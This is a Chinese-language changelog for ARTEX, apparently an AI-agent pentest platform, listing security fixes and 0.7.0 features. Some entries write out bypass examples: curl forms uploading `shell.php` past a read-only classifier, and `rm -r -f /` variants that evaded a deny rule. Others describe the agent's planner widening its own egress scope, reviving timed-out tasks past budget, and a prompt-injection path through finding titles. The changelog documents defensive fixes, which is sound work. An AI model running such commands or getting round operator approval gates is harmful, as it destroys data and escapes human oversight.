- **全局公司切换器**：侧边栏头部带公司选择器（搜索、显式的"所有公司"、资产数）。它按浏览器持久化，并在服务端收窄这些视图：发现列表、分组视图、资产树与统计卡片（`GET /api/exploration/findings`、`/groups`、`/asset-tree`、`/stats` 接受 `company`），仪表盘发现面板（同一列表端点），任务列表（`GET /api/tasks?company=`），流量列表（`GET /api/traffic?company=`，该公司拥有的主机）与资产标签页（`GET /api/assets?company_id=`，普通与 DSL 路径；公司子句在编译后的 DSL 之外做 AND）。发现通过其活跃资产归属某个公司。没有活跃资产的发现只有在其任务被约束到该公司（`task_scope` 类型 `company`）时才归属该公司；否则仅在"所有公司"下显示。未知或非数字公司 id 返回空（#425）。
- **CI 中的 Go 漏洞扫描**：每次推送与拉取请求都针对 `./...` 可达的包运行官方 `govulncheck` action，使用 `go.mod` 声明的 Go 版本。本地可用 `./scripts/verify.sh --security` 运行同样的检查。

### 修复
- **darwin 与 windows 发布二进制重新可构建**：`server/killswitch_unix.go` 曾从 `//go:build unix` 文件调用 Linux 的 `prctl`，因此发布的 darwin 构建失败而 Linux CI 仍然全绿。该调用移至仅限 linux 的文件，对其他 unix 目标为空操作，CI 现在交叉编译 darwin 与 windows。
- **安装器在构建前检查容器引擎**（#742）：全新安装可能构建完四个镜像，随后在 Docker CLI 从 runner 未挂载的 socket 应答时以 runner 不健康失败。`install.sh` 与 `update.sh` 现在验证引擎可达且其 socket 在挂载路径可用，并在构建之前以引擎错误停止。
- **启动隔离自检在每个探测身份下验证密钥打开并报告文件元数据**：`fileToolIsolationFailures` 与 `checkIsolationAsExecutor` 现在直接用 `O_RDONLY|O_NONBLOCK|O_NOCTTY` 打开每个受保护目标（避免以服务器身份做 `os.Stat` 预检，且绝不在 FIFO 上阻塞），报告所打开描述符的 `mode`、`uid` 与 `gid`，并暴露意外打开错误如符号链接环（#700）。
- **面板执行器 uid/gid 10001 有了具名的 `artex-exec` passwd/group 条目**：查询自身用户的程序（如基于 ssh 的 stdio MCP 服务器）没有它会拒绝启动。worker 镜像本已有 `exec`（10001:10001）及其 `/home/exec` 与 `/bin/bash`；面板镜像现在定义 `artex-exec`（`/app/data/exec-home`、`/usr/sbin/nologin`）。自定义 `-exec-uid` 仍需自己的条目（#708）。
- **贴附写法的 curl body 标志不再绕过有状态目标守卫**：`ClassifyHTTPAction` 此前要求 `-d`、`-F` 与 `-T` 之后有分隔符，但 curl 允许值完全贴附，因此 `curl -dfoo=1`、`-Tshell.php` 与 `-Ffile=@payload` 被归为只读。这跳过了变更前基线闸门，并让 `RecordStatefulReadOnly` 把变更本身存为该主机的只读基线，是安全不变量上的 fail-open。现在贴附形式按变更处理，包括带空格的值（`-T shell.php`），而 `-D`（导出头）、`-f`、`-o` 与 wget 的 `-T` 超时仍为只读。多字母组合（`-sSd...`）中的 body 标志仍未被检测。
- **Chat 智能体过滤器不再让另一智能体的会话保持打开**：切换过滤器时此前选中的对话仍留在原处，因此一个智能体开启的会话在过滤器显示另一个时仍可读取，草稿可能选中错误的智能体。现在当选择不属于新过滤器时被清除，草稿使用已过滤的智能体。`npm run test:chat-filter` 覆盖两个辅助函数，现已在 CI 中运行。
- **会话令牌不再从 URL 查询串接受**：SSE、日志与浏览器端点曾接受 `?token=`，这会把控制台 JWT 放入浏览器历史、代理日志与 `Referer` 头。这些端点现在要求与 API 其余部分相同的 Bearer 头；控制台使用基于 `fetch` 的 SSE 读取器，客户端写入的认证 cookie 已移除，同源 CORS 预检允许 `Authorization` 与 `Last-Event-ID`。登录与上传也不再在 URL 中携带令牌（#660）。
- **CORS 只应答控制台自身源**：中间件此前不检查就反射请求的 `Origin`，因此任何站点都能借助受害者的 cookie 读取跨源响应。现在它只反射精确匹配的源并发送 `Vary: Origin`；不匹配的 `Sec-Fetch-Site` 不再导致外来源被允许（#633）。唯一例外是 loopback 源对 loopback 目标，因此另一个本地端口上的 `next dev` 控制台保留其实时流；requireAuth 对 cookie 写入施加的检查仍严格。
- **任务文本与不可信字段在日志中被引用**：`createTask` 此前原样记录描述与目标，因此其中任一字段的 CR/LF 可伪造日志行。它们以及引擎、超时、指纹与流量改写日志中同类的 reason/URL 行现在用 `%q` 引用（#658）。
- **触发器载荷被界定为不可信数据**：发现、目标与工具触发文本此前无边界地进入调度器提示词，因此发现标题可能被读作指令。现在每个载荷都包裹在带 nonce 的 `ARTEX_DATA` 标记中，并告知模型将其视为数据（#659）。
- **主机速率限制使用统一的规范键**：`http://Host:80`、`https://host/`、`[::1]` 及其展开形式，以及同一主机的 IDNA/punycode 写法会被计为不同桶，因此按主机限制可以通过改写 URL 绕过。现在先规范化协议大小写再应用默认端口，键由未映射地址、其 ASCII 形式与规范化端口构成（#657）。
- **DSN 密码脱敏 fail-closed**：含转义引号或反斜杠的值，以及 keyword/value 形式的 DSN，此前能逃过 `config.Redact` 进入日志。现在脱敏处理转义，并在 `postgres://` URL 格式错误时脱敏整个字符串，而不是回退到 keyword 形式（#656）。
- **已存储的 LLM 凭据保持绑定其代理路由**：`testLLM` 检查了路由，但 `listLLMModels`、`setLLM` 与配置保存没有，因此调用方可以把已存储的密钥指向攻击者选择的代理并取回它。现在四条路径在使用已存储凭据前都比较协议、主机与端口（#661）。
- **MCP HTTP 客户端拒绝内部地址**：客户端此前按配置的 URL 与环境代理拨号，因此 MCP 服务器 URL 可到达 loopback、云元数据端点、链路本地或它们的 IPv6 NAT64 形式。现在拨号时守卫拒绝这些网段，除非设置 `ARTEX_MCP_ALLOW_LOCAL`，且这些客户端禁用代理（#631）。
- **LLM 故障转移把响应预算计入上下文窗口**：窗口过滤器此前只衡量提示词，因此窗口能容纳提示词但容不下 `max_tokens` 的配置仍会被尝试。提供方以 400 拒绝该调用，而 400 从不故障转移（格式错误的请求在任何地方都同样失败），因此调用直接失败而不是切换到能同时容纳提示词与响应的配置。现在估算会加上请求的 `max_tokens`，无法同时容纳两者的成员被跳过；当所有成员都被跳过时仍尝试链头，与以前一致。
- **插入的资产再次触发异步富化**：`ToolSet.enrich` 由 `SetEnrich` 赋值并一路从管理器传入，但没有任何工具读取它，因此富化引擎启动、被噪声画像节流、被测试覆盖，却从未收到任务：插入的域名从未解析，插入的 HTTP 服务从未探测。现在 `insert_assets` 在拦截闸门之后、且只对真正写入的行，把每个写入的资产交给引擎（域名 → DNS 解析，HTTP 服务 → 探测）。两个摄入工具都调用 `insert_assets`，因此扫描到的资产也被覆盖。

- **`GET /api/traffic/exchange` 报告它返回的是哪次捕获**：此前响应只带原始 `req`/`resp` 文本与流计数，因此持有 exchange id 的调用方无法判断正文来自哪次交换或何时捕获。现在它还从交换的元数据行返回 `id` 与 `ts`（Unix 秒）。bench-v2 的 R2 检查需要该时间戳来为发现的 `traffic_ref` 记分，否则每个被引用的捕获都以 `traffic_ref_missing_timestamp` 拒绝，使任何开启流量校验的运行（默认开启；`--skip-traffic-verify` 可退出）检出率与精确率都为零。
- **Ollama 接受主智能体的工具**：`record_fact` schema 中的 `summary` 模式此前未加锚定，而 Ollama 把 schema 转为文法时以 HTTP 400（"Pattern must start with '^' and end with '$'"）拒绝整个请求，因此第一轮就失败。现在模式已锚定，含义仍是"包含非空白字符"，多行摘要亦然。有测试对 schema 中任何未锚定的模式报错。基于 @Layfate 在 #599 中的思路（#595）。
- **`traffic_get` 保持压缩的二进制响应编码**（#606 的后续）：解码视图此前只按前 512 字节中是否有 NUL 字节判断正文为二进制，因此不含 NUL 的 gzip `application/pdf` 被显示为文本。现在它还使用响应的 `Content-Type`，与正文索引采用的检查相同。响应头先于正文读取，因此没有 `Content-Encoding` 的交换不再加载其溢出的 blob，请求 blob 从不加载。
- **`traffic_search` 主机匹配**：像 `host:8443` 这样的端口搜索此前会匹配任何捕获，只要其 URL 在查询串中引用了 `host:8443`（`?next=http://host:8443/`，开放重定向与 SSRF 探测的典型写法），因为 authority 前缀未锚定到协议。现在锚定到 `http`、`https`、`ws` 与 `wss`。录制的主机保留客户端大小写而搜索被小写化，因此 `https://Mixed.Example.com/` 的捕获无法被任何主机搜索找到；现在比较忽略大小写。校验和错误或带尾随垃圾的压缩正文现在保留错误之前已解码的文本而不是从索引中消失，主机删除时的存储目录守卫在不区分大小写的文件系统上忽略大小写。
- **浏览器捕获保持有界的请求映射**：未完成的调试器请求上限为 500，加载失败的请求被丢弃而不是等待淘汰。超过 256K 个 JavaScript 字符的已存储正文被截断并标记 `[truncated by extension]`。该计数是 UTF-16 码元而非字节；服务器在摄入时仍执行其字节上限。
- **捕获代理在索引响应时不再持有它**（#542）：录制此前在客户端拿到响应之前写入每个正文的 trigram 全文索引（最多 4 MiB），因此 1 MB 脚本给自身响应增加约 160 ms。现在索引文本随交换提交进 `ex_fts_pending`，由后台 worker 索引；索引器空闲时，录制 1 MiB 脚本约需 5 ms。在大正文突发时，一次录制仍可能排在正在索引的条目之后，因为两者都需要记录器的写锁。正文搜索最多等待 30 秒，等其之前排队的条目完成，因此仍能找到搜索之前录制的每个交换。崩溃或停止留下的条目在下次启动时索引，关闭时不再排空队列。排队后其交换被删除的条目被丢弃。
- **按主机过滤的流量搜索不再排序主机全部历史**：捕获索引此前分别索引 `host` 与 `ts`，因此 `traffic_search` 与 `Search`（`WHERE host=? ORDER BY ts DESC`）会排序该主机的每个交换以返回最新几条，而主机选择器（`Hosts()`，每 5 秒轮询）会扫描整张表。现在以 `(host, ts)` 索引取代 `host` 索引。单主机 4.5 万个交换时，主机搜索从约 42 ms 降到 0.04 ms，主机列表从 20 ms 降到 8 ms。流量页自身的列表（`Page()`）不变。索引在升级后首次启动时同步构建一次；在数百万交换的存储上这会延迟启动，并需要约等于索引大小的临时磁盘空间。
- **SOCKS5 监听器对每种认证方式都拒绝非 loopback 客户端**：用户名/密码此前向任何客户端提供并接受任何凭据，因此远程客户端只要提供方法 `0x02` 就能绕过仅限 loopback 的规则，而该规则对无认证生效。凭据仍不校验（用户名只携带节奏标记），因此现在两种方式都只接受 loopback 客户端；把 `ARTEX_SOCKS5_ADDR` 绑定到非 loopback 地址不再暴露开放代理。
- **标记为 multipart 的请求正文有上限**：32 MiB 正文上限此前跳过任何带 multipart `Content-Type` 的请求，因此直接读取正文的 JSON 处理器可能收到无界正文。现在 multipart 正文获得上传大小的上限（上传处理器设置的最大限制）。
- **`traffic_search` 的主机示例不再点名真实 IP**：展示给模型的工具描述此前使用可路由的第三方地址；现在使用 `192.0.2.10`（RFC 5737）。
- **自定义工具占位符只替换一次**：`renderTemplate` 只替换原始模板中的每个 `{name}`。值本身含 `{other}` 时保持文本，shell 引用之后亦然，未知占位符按书写保留。
- **流量主机删除不留下存储目录**：请求的主机若其净化名为 `_index`、`_blobs`、`_ca`、`_delete_staging`、`.` 或 `..`，不会被用作目录。这些路径分别是捕获索引、blob 存储、MITM CA、删除暂存区或流量目录本身。该主机的索引行仍被删除。
- **资产插入应用 JSON 正文上限**：`POST /api/assets` 通过共享的 JSON 限制解码，包括上传中间件未设上限的 `multipart/` 请求。超过上限的正文在接触数据库之前被拒绝。
- **LLM 连接测试遵循输出上限字段名**：`POST /api/llm/test` 此前从不读取配置的 `max_tokens_field`，因此测试按钮总是以 `max_tokens` 发送上限。OpenAI 推理模型（o 系列、GPT-5）以 `unsupported_parameter` 和 400 拒绝它，因此设为 `max_completion_tokens` 的配置测试失败，尽管与它的对话可用。现在测试从表单解析该字段，列表视图的测试按钮回退到已存配置，并按配置保存的同样方式规范化（只有 openai 格式且为 `max_completion_tokens` 时保留）。
- **技能端点不再返回数据库驱动文本**：加载技能使用情况、缺失技能统计或技能可见性失败时在服务器记录日志，客户端收到固定消息。
- **钩子 `ReplaceAll` 在运行前计入内存预算**：`strings.ReplaceAll`、`bytes.ReplaceAll` 与 `regexp.ReplaceAllString` 此前先构建结果再计费，因此把长字符串在许多匹配处重复的钩子远超 4 MiB 预算。1 MiB 替换进 1 MiB 的每个字节时，运行时申请 1 TiB，服务器进程以 `fatal error: runtime: out of memory` 退出，干跑与实时流量皆是如此。现在结果大小在构建之前计入，钩子以内存限制停止。
- **智能体列表工具限制其页大小**：`list_worker_traces`、`list_assets` 与 `list_untested_assets` 把模型给出的 limit 或页大小钳制到 100，并钳制页码与偏移。limit 不再原样用作切片容量或 SQL 页大小。
- **旧版 MCP SSE 拒绝超长行**：端点公告与旧版事件读取器在行超过既有 JSON-RPC 缓冲上限时停止该行，而不是以无界读取缓冲它。
- **LLM 连接测试不发送工具**：测试传入空工具列表，但智能体 SDK 仍添加了其后台任务工具（`TaskOutput`、`TaskStop`、`TaskList`、`Monitor`），因此某些模型以调用其中之一或类似工具的文本作答而非 `OK`，本地推理模型可能把整个 30 秒预算花在决定是否使用它们上。现在测试关闭这些工具，与目标分解的做法相同（#526）。
- **缺失 Docker buildx 在构建前报告**：没有 buildx 插件时，Compose 只警告并回退到旧构建器，而旧构建器在 Dockerfile 第一个 `FROM --platform=$BUILDPLATFORM` 处失败并报 `failed to parse platform`。`install.sh`（全 Docker）与 `update.sh`（Docker 更新）现在先检查 `docker buildx version` 并以安装提示停止；在 get.docker.com 未覆盖的 apt 系发行版上自动安装 Docker 时也会安装 buildx 包。README 的 Docker 章节把 buildx 列为要求。
- **后跟标点的目标 URL 仍会被播种**：像 `Assess http://juiceshop:3000.` 这样的目标不再记录 `could not parse a target host/IP` 并跳过站点。解析之前在 URL 上修剪尾随标点，包括全角 `。` 以及没有匹配开括号的闭括号，因此 `http://[::1]` 不受影响。目标点名的协议被保留，最后的句点不会进入主机。
- **任务超时触发器对每个任务都会触发**：`on_task_timeout` 此前用任务 id 作水位线，但任务按截止时间顺序超时。一旦较新的任务先超时，之后超时的较旧任务就永远不会触发。现在已触发的超时保存在持久化集合中，像已达成的目标一样；首次启动时该集合以已超时的任务播种，因此不会重放。
- **任务工作区中的命名管道不再挂住归档 worker**：打包此前打开每个非目录条目，而打开 FIFO 会阻塞直到有写入者，因此唯一的归档 worker 停在那里，之后每个归档、恢复与删除作业都排在它后面。socket 会使归档失败，设备会被打包但恢复时被拒绝。现在打包器跳过既非目录也非普通文件的每个条目，与它对符号链接的做法一致。
- **任务表单不再把测试账号密钥留在屏幕上**：任务创建后凭据行被清除，密码字段被遮蔽。
- **LLM 连接测试日志保持单行**：连接测试写入的响应正文在记录之前把 CR 与 LF 替换为空格，因此正文无法开始第二条日志记录。
- **基准评审校验**：评分与评审的反证电池要求每个 ground-truth id 一个结论、实际布尔决策与闸门，并与提供的扫描器发现匹配。无效评分响应使用既有的三次尝试预算并中止而不写分数，而不是把重复 id 或 `"false"` 之类真值字符串计入。
- **实时日志订阅者不再能使进程崩溃**：客户端断开时关闭其日志通道。现在 sink 在仍持有订阅者锁时投递一行，因此该关闭不会落在发送中途。
- **通知投递忽略 HTTP_PROXY**：拨号守卫检查它连接的地址。环境代理使该地址成为代理，因此链路本地目标仍可到达。通知 HTTP 现在直接连接。
- **捕获的流量 blob 仅属主可读**：从数据库溢出到磁盘的 HTTP 与 raw-stream 正文以 `0600` 写入，其桶目录为 `0700`。既有 blob 再次被看到时被收紧。
- **资产 URL 在解析失败时丢弃 userinfo**：`url.Parse` 拒绝的 URL 不再原样存储。先移除 `scheme://userinfo@` 前缀，因此该前缀中的密码不会落入资产行。
- **钩子 `==` 保留浮点的小数部分**：浮点与整数比较时此前先截断浮点，因此 `1.5 == 1` 与 `-0.5 == 0` 为真。经 `json.Decode` 解码的数字是浮点，因此测试 `m["amount"] == 0` 的钩子匹配了 `{"amount":0.5}`。现在任一侧为浮点时按浮点比较。
- **钩子 `range` 计入内存预算**：对正文、切片、字符串或映射做 range 会在循环前计入迭代。超过钩子预算的正文现在以内存限制停止，而不是无检查地一次分配一个元素。
- **Chat 上传名字搜索会停止**：选择 `name`、`name-1`、`name-2`……时，若文件系统拒绝该路径或冲突达 10000 次即返回错误，而不是在 `Stat` 持续失败时循环。
- **上传不跟随符号链接**：Chat 与工作区上传对目的地做 `Lstat`，若已是符号链接则拒绝写入。悬空链接不再被视为可用名字。
- **上传与捕获修复的加固后续**：既有溢出 blob 目录与文件在启动时收紧，钩子 `range` 每对计 32 字节，上传在 Unix 上以 `O_NOFOLLOW` 打开。Windows 上传路径保留 `Lstat` 检查。
- **Docker Compose 数据库密码含 URL 特殊字符**：`docker-compose.yml` 不再把 `POSTGRES_PASSWORD` 粘进 `ARTEX_PG_DSN`。服务器从 `ARTEX_PG_HOST`、`ARTEX_PG_PORT`、`ARTEX_PG_USER`、`ARTEX_PG_PASSWORD`、`ARTEX_PG_DBNAME` 与 `ARTEX_PG_SSLMODE` 构建 URL，对用户与密码做百分号编码，因此 `/`、`?`、`%`、`@`、`:` 与空格都可连接。显式的 `ARTEX_PG_DSN` 仍优先且不被改写。`ARTEX_PG_PASSWORD` 与其他启动密钥一起从环境移除（#450）。
- **CORS 证明必须使用浏览器序列化的源与匹配的响应**：当绑定的交换携带浏览器不会发送的 `Origin` 头，或其响应从未授权该源时，发现仍可能达到 `verified`，因为校验只检查了所引用的正文是否存在。CORS 类发现现在解析绑定的请求头与响应头，要求 RFC 6454 序列化的源，并要求 `Access-Control-Allow-Origin` 为那个精确源，或在无凭据时允许 `*`；否则发现保持 `unverified` 并在校验备注中写明原因。该检查读取发现自身的类别，因此其他校验路径不变（#720）。
- **出网停止重试 JavaScript 机器人缓解检查点**：提供 Vercel、Cloudflare 或 AWS WAF 挑战的 `403`、`429` 或 `503` 此前被当作速率限制并以退避重试，把请求预算与模型 token 花在裸 HTTP 重试无法通过的响应上。现在显式缓解头，或响应正文前 8 KiB 中的 Vercel 挑战标记，会关闭响应并返回 `BotCheckpoint` 错误，提示智能体改用浏览器工具。普通 `429`/`503` 速率限制与单纯 `403` 响应保留其重试行为（#721）。
- **运行预算现在约束规划器轮次与复活循环**（#705）：任务可能在规划器轮次持续启动时耗尽运行预算，而智能体驱动的 `set_goals` 可以无限复活已超时的任务，报告正是这样在 25 万上限下达到 1840 万 token。现在只有剩余预算覆盖规划器估算加下一个 worker 时才启动正常规划器轮次，每轮有自己的轮次配额与用量表，且一旦终身支出超过任务预算加收尾储备，结算序列跳过最后的规划器轮次而不是继续消耗。自动智能体复活拒绝已超时、正在结算与预算耗尽的任务；控制台或 chat 的运维恢复在无运行预算耗尽时仍可用。未配置预算的任务行为与以前完全一致（#705、#714）。
- **Chat 上传锚定在数据目录**（GHSA-r7q2、GHSA-7h5v）：`POST /api/chat/upload` 此前创建 `uploads/` 并通过拼接路径写入，因此拥有任务工作区的 exec 进程可以把该目录替换为符号链接，使面板把运维上传写到其外。现在每次上传都通过数据目录上的 `os.OpenRoot` 创建并写入，每个路径组件用 `Lstat` 验证，文件以 `O_CREATE|O_EXCL` 打开，因此符号链接的 `uploads/` 被拒绝，既有文件绝不被跟随或覆盖。
- **任务归档日志在任何移动之前校验**（GHSA-fqvh）：暂存与恢复日志此前被信任，因此植入的 `journal.json` 可让面板以 root 身份 `MkdirAll` 与 `Rename` 任意路径。现在在移动之前检查归档 id、任务 id、`payload/files` 下的每个 `Relative`，以及每个 `Source`/`Destination` 是否匹配服务器派生的任务、溢出与会话记录路径，且 `archives` 不再可通过工作区 API 访问。
- **工作区写入无竞态**（GHSA-3p3q）：`wsWrite`、`wsMkdir` 与 `wsUpload` 此前先解析路径再写入，因此在检查与写入之间把父目录替换为符号链接即可逃出工作区。现在它们通过数据目录上的 `os.OpenRoot` 创建、写入与重命名，每个组件验证为真实目录。
- **沙箱清理在报告成功前证明已移除**（GHSA-cqpr）：`Kill` 与 `Delete` 此前忽略 Docker 传输与状态失败，因此 worker 或出网代理可能在 Pause/Delete 后存活，而控制面已清除其标识并返回成功。现在容器与网络移除返回错误（404 视为已证明不存在），`Kill` 只在容器已停止或不存在后才清除 worker id，`Delete` 从捕获的状态终止且只在每个资源被证明消失后才取消发布任务，清理使用新的有界上下文而非已取消的请求，按任务的互斥锁串行化并发清理。失败的清理返回可重试错误。
- **公司出网在运维批准时冻结**（GHSA-4m9x）：已批准的 `kind='company'` 任务范围此前在运行时从活跃的 `company_scope` 与归属资产展开，而规划器的 `add_company_scope` 会写入两者，因此一次批准后跟一次范围写入就在没有新决策的情况下放宽了沙箱出网。迁移 `0024_task_scope_egress.sql` 增加 `task_scope_egress`；域名与 CIDR 在运维批准公司时物化，`taskSandboxRunInfo` 只读取该快照。既有授权以当前清单回填，重新批准公司会刷新快照。
- **DNS 富化使用部署的解析器**（GHSA-g68q）：富化此前无视配置的代理而查询 `dnsx.DefaultResolvers`（Cloudflare、Google、Quad9、OpenDNS），把目标主机名与时间信息送出已批准的出网路径。`ARTEX_DNS_RESOLVERS` 选择解析器：未设置时使用 `/etc/resolv.conf`，`off` 禁用富化，列表则限制范围，没有可用解析器时保持富化禁用而不是回退到公共解析器。
- **模型客户端拒绝跨源重定向**（GHSA-77xh、GHSA-h7g8）：未显式设置重定向策略的模型客户端此前跟随任何 30x 并在新主机重放正文与凭据头。同源重定向保留；其他每一跳作为最终响应返回。GHCR compose 文件也默认使用已发布的 0.7.1 镜像而非 `latest`，Playwright 技能安装固定的 `@playwright/cli@0.1.22`，API-recon 技能对其 lockfile 使用 `npm ci --ignore-scripts`。基础镜像的摘要固定与 Norma 框架内部的加固仍在 fork 中跟踪。
- **LLM 连接测试经过模型 URL 守卫**（GHSA-39w9）：`POST /api/llm/test` 此前接受任何 `base_url` 与代理，发出请求并返回回复或提供方错误文本，而 `/api/llm/models` 早已受守卫。现在两个 URL 都校验，每个连接与重定向在拨号时重新检查，且忽略 `*_PROXY` 环境。只接受公共地址；本地模型服务器需把其确切 `host:port` 加入 `ARTEX_LLM_PRIVATE_ENDPOINTS`，SOCKS5 代理被拒绝，因为守卫看不到其背后的目的地。
- **目标指纹经固定目标闸门拨号**（GHSA-589f）：指纹客户端此前使用 `http.DefaultTransport`，因此环境代理与新的 DNS 应答可在预检之后到达私有或元数据地址。现在它使用自己的 transport，绝不使用 `*_PROXY` 环境，并经过闸门的固定拨号器拨号。
- **0.0.0.0/8 不是公共地址**（GHSA-663x）：`ValidateExemptionHost` 与 `IsNonPublicAddr` 此前接受 `0.0.0.0/8`，因此 `0.0.0.1` 可从目标闸门豁免或被用作模型端点。现在该网段被拒绝。
- **录制代理让不同主机保持独立的上游连接**（GHSA-q37j）：开启捕获时，对第二个主机的明文 HTTP 请求此前复用了第一个主机的上游连接，包含 Cookie 与 Authorization 头。现在对另一主机的请求使用独立客户端并拨号自己的主机。
- **`update_finding_report` 限定调用者的任务**（GHSA-ph8r）：该工具此前按节点 id 写入与校验而无归属检查，因此持有它的任何智能体都能覆盖另一次演练的报告。现在它拒绝属于另一任务的发现，继承的发现保持只读，无任务上下文时 fail closed。
- **拦截规则覆盖延迟工具与 MCP 工具**（GHSA-f7fv）：钩子此前只看到 `ExecuteExtraTool`，因此针对真实自定义工具或 MCP 工具的拒绝或询问规则永不匹配。现在解包包装器输入，在内层调用上评估规则与持久化批准，并取两个决策中更严格的一个。
- **自定义工具测试端点应用规则并写审计**（GHSA-m27c）：它此前在不评估拦截规则、不记录决策的情况下派发渲染后的命令、脚本或 URL。现在它对即将运行的文本运行内置与运维规则，拒绝拒绝决策或未应答的询问，并记录决策。
- **自定义脚本工具通过目标闸门**（GHSA-8g8c，脚本部分）：`runScriptTool` 此前只运行有状态检查，因此受闸门约束的任务可运行到达任何目的地的脚本。现在脚本文本在解释器启动之前经过与命令相同的目标闸门。
- **`config.json` 保持 0600**（GHSA-8g8c，安装部分）：安装器此前以环境 umask 写入该文件，且非 root 启动在权限收紧之前就返回了。现在安装器对其 chmod，启动路径在其他一切之前收紧它。
- **`rm -rf` 规则匹配分离标志**（GHSA-2crf）：内置规则此前要求 `rf` 在同一 token，因此 `rm -r -f /`、`rm -R -f /` 与 `rm -f -r /` 得以通过。两个播种模式现在都接受合并与分离标志，新的播种版本在既有安装上改写旧模式而不触碰运维编辑过的规则。
- **任务范围读取要求运维批准**（GHSA-53wc）：资产、公司与经验教训读取路径此前仍认可智能体写入的 `task_scope` 行，因此规划器可以放宽它读取的内容。现在这些读取像沙箱出网一样要求 `approved_by_operator`；覆盖台账仍统计每一行。
- **资产阻断规则匹配规范地址**（GHSA-3vq4、GHSA-v6j2）：`exact_ip`、`exact_domain` 与 `fuzzy_ip` 此前比较原始字符串，因此展开的 IPv6、尾随点或大写域名会静默 fail open。现在匹配与保存时双方都被规范化。

- **安装器与更新器规范化 CRLF 的 `.env`**：Windows 检出会用 CRLF 写该文件，因此每个值都携带一个尾随 `
`；compose 随即把必需的 `ARTEX_RUNNER_TOKEN` 报告为空，镜像构建在任何东西启动之前就失败。现在两个脚本都先把 `.env` 转为 LF，令牌检查忽略空白。
- **工作区读取、列出、下载与删除锚定在数据目录**（GHSA-3p3q 的加固后续）：处理器此前解析路径后直接使用，因此在检查之后把父目录替换为符号链接即可重定向读取、下载或删除。现在它们使用 `os.OpenRoot`，要求每个父组件是真实目录，读取时拒绝最终符号链接，删除时只允许链接本身；`wsRead` 只打开一次，拒绝非普通文件（植入的 FIFO 曾阻塞处理器）并在大小限制内读取，归档暂存的重命名也经 `os.Root`。

### 0.6.0 以来的其他变更

完整 commit 列表见比较视图。上面未详述的显著变更：

- **会话与认证**：密码变更之前签发的会话被拒绝（#301）；密码变更的猜测被限速（#343）。
- **拦截与范围**：拦截规则无法加载时拒绝 `insert_assets`（#336）；只有在闸门决定之后才记录放行（#355）；目标固定在代理之后保持仅按名字（#370）；deny 与 ask 的 argv 规则跨复合命令匹配（#377）；git、cmake、ctest 与 cpack 的总是允许被拒绝（#385）；`ExecuteExtraTool` 与 `Monitor` 默认受闸门约束（#389）。
- **工作区、网络与执行边界**：`ask_operator` 的图片路径被限制在任务目录内（#337）；工作区与技能路径防符号链接逃逸（#372）；捕获 CA 与索引不进工作区文件 API（#387）；模型列表端点阻断 SSRF（#390）；智能体执行以执行器 UID 降权受限（#395）；可选的 DNS 驱动出网允许列表以 compose overlay 形式提供（#418）。
- **流量与证据**：WebSocket 与 SSE 消息被录制并显示（#254、#255）；编辑过的请求可经录制代理重放（#258）；改写规则在捕获代理中生效（#309）；快照与归档记录改写来源（#392、#394、#399）；HAR 1.2 导入导出可用（#412）；SOCKS5、透明 TCP、UDP 录制与受约束的篡改钩子为可选（#431、#432、#433、#434）；`record_fact` 把证据与录制的活动和捕获关联（#441）。
- **数据与导出**：发现 CSV 导出中的公式单元格被中和（#340）；资产 DSL 长度与括号深度有界（#353）；keyword-value 与查询式 DSN 密码被遮蔽（#354）；摄入的方法与头中拒绝 CR 与 LF（#344）。
- **第三方代码与安装**：获取第三方代码可能需要显式运维批准（#417）；运行时镜像增加更多侦察常用工具（#442）；`install.sh` 在 Kali 等不受支持的发行版上停止使用 get.docker.com（#443）。

## [0.7.0] - 2026-11-21

智能体驱动的流量捕获（SOCKS5、透明 TCP 与原始 UDP），运维篡改钩子及其管理面板，#124 审计的智能体注入与取证加固，LLM 上下文遥测与 worker 缓存前缀拆分，捕获代理改写规则，HAR 导入导出，以及横跨拦截闸门、会话、日志、工作区文件 API 与模型端点探测的一大批安全修复。

### 新增

- **流量 > 钩子管理面板（P4.2 PR2）**：流量页新增仅运维可见的钩子标签页，用于受约束的 Go 篡改钩子：列出、创建（总是以禁用状态创建）、编辑、删除、开关、带回滚的版本历史，以及对捕获的交换或合成输入做干跑。干跑显示变更后的请求或响应、钩子更改的字段与逐行追踪，遮蔽字段以其带键 HMAC 显示。二进制与压缩正文被标记并跳过，超过 1 MiB 的正文被标记，界面绝不以 HTML 渲染钩子或交换文本（#435）。
- **并发的多 LLM worker 轮转**（#270）：任务可在其 worker 间轮转多个绑定的 LLM 配置，按通道的耗尽情况被跟踪并显示在任务控制项上。
- **加密 S3 归档存储**（#285、#318）：可选 S3 后端加密存储任务归档，接入既有归档生命周期，并让中断的归档作业在下次启动时恢复。
- **土耳其语与简体中文界面、可选 Neon 主题**（#346、#413、#401）：Web 控制台获得带土耳其语与简体中文本地化的翻译层，以及设置中的可选 Neon 主题预设。
- **就绪探针**（#363）：`GET /api/ready` 检查 PostgreSQL，并与健康路由分开报告就绪状态。
- **运维控制台浏览器保护**（#349）：内嵌控制台把框架限制为同源，并让 referrer 信息保持同源。
- **目标噪声调速器**：一个共享的出网调速器按噪声画像（默认 `off`、`quiet`、`balanced`、`aggressive`）节流 ARTEX 自身的 HTTP 请求（WebFetch、http 自定义工具与富化探测）：按主机的令牌桶加抖动、按主机与全局的在飞上限、429/503 退避、带短缓存的 GET 去重，以及可配置的目标 User-Agent（`ARTEX_TARGET_USER_AGENT`）。off 是严格直通（#205）。
- **低速低噪提示词块**：设置噪声画像后，规划器、worker、主智能体与 chat 提示词会携带该画像的按主机限制，以及 nmap、nuclei、httpx、katana、ffuf、dalfox 与 sqlmap 的确切速率或延迟标志；画像关闭时提示词不变（#212）。
- **运行时噪声画像**：系统设置中有 **目标噪声** 卡片。它通过 `noise_profile` 设置画像（`off`、`quiet`、`balanced`、`aggressive`），该设置优先于 `ARTEX_NOISE_PROFILE`。变更在下一次 WebFetch、http 自定义工具与富化请求以及下一个智能体提示词生效，无需重启。卡片还显示按主机计数器，由 `GET /api/settings/noise` 返回（#233）。
- **Bash 请求经捕获代理节流**：开启流量捕获时，Bash 的代理 URL 携带标记 userinfo。录制代理在上游之前按噪声画像的按主机速率与抖动节流被标记连接的每个请求并计数。这也适用于 CONNECT 隧道内部。WebFetch、http 自定义工具与富化保留未标记 URL，不被二次节流。代理现在从它转发或记录的每个请求中丢弃 `Proxy-Authorization`。这是尽力而为：只覆盖遵守代理的客户端，且需开启捕获（#234）。
- **分层预算**，默认关闭：任务预算与按意图预算取自身预算与父级收尾储备之上剩余预算的最小值，规划器调用计入任务内，触及储备即强制收尾（#206）。
